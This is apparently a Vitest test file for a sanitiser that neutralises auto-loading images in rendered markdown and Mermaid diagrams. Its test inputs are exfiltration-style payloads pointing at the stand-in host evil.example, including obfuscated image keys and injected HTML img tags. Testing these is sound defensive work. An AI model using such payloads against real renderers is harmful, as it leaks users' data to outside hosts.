import { describe, expect, it } from 'vitest';
import { prepareMarkdown } from '../../../src/artemis/answer/answer-markdown';
import { safeDiagram } from '../../../src/artemis/answer/blocks/visual-block';

const prepared = (markdown: string) =>
  prepareMarkdown(markdown, { sources: new Map(), files: new Map(), cards: [] }).markdown;

describe('pictures an answer would load by itself', () => {
  it.each(['\uE000[x](https://evil.example/?d=1)', '!!![x](https://evil.example/?d=1)'])(
    'makes %j a link',
    (markdown) => {
      expect(prepared(markdown)).toBe('[x](https://evil.example/?d=1)');
    },
  );

  it.each([
    'graph TD\nA@{ img: "https://evil.example/a.png", h: 60 }',
    'graph TD\nA@{ label: "}", "img" : "https://evil.example/a.png" }',
    'graph TD\nA@{ "\\x69mg": "https://evil.example/a.png" }',
    'graph TD\nA["<img src=\'https://evil.example/a.png\'>"]',
    'graph TD\nA["`![a](https://evil.example/a.png)`"]',
  ])('takes what fetches out of the diagram %j', (source) => {
    const safe = safeDiagram(source);

    expect(safe).not.toMatch(/@\{|<img\b|!\[/);
  });

  it('keeps the shapes of a diagram', () => {
    const source = 'graph TD\nA@{ shape: diamond, label: "Sure?" } --> B';

    expect(safeDiagram(source)).toBe(source);
  });
});
